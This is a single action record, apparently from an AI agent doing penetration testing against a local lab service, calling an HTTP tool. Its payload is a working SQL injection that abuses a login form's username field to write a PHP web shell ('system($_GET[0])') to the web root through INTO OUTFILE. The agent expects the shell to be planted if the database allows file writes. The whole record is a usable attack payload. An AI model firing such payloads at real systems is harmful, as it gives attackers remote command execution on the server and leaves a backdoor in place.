# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s; Success means webshell written, check error if FILE privilege denied","directly_call_identifier":"sqli_into_outfile_webshell","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","keyword":"response","method":"POST","post-params":"username=' UNION SELECT '\u003c?php system($_GET[0]);?\u003e' INTO OUTFILE '/var/www/html/x.php'#\u0026password=x\u0026submit=submit","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32812/index.php"}}
```

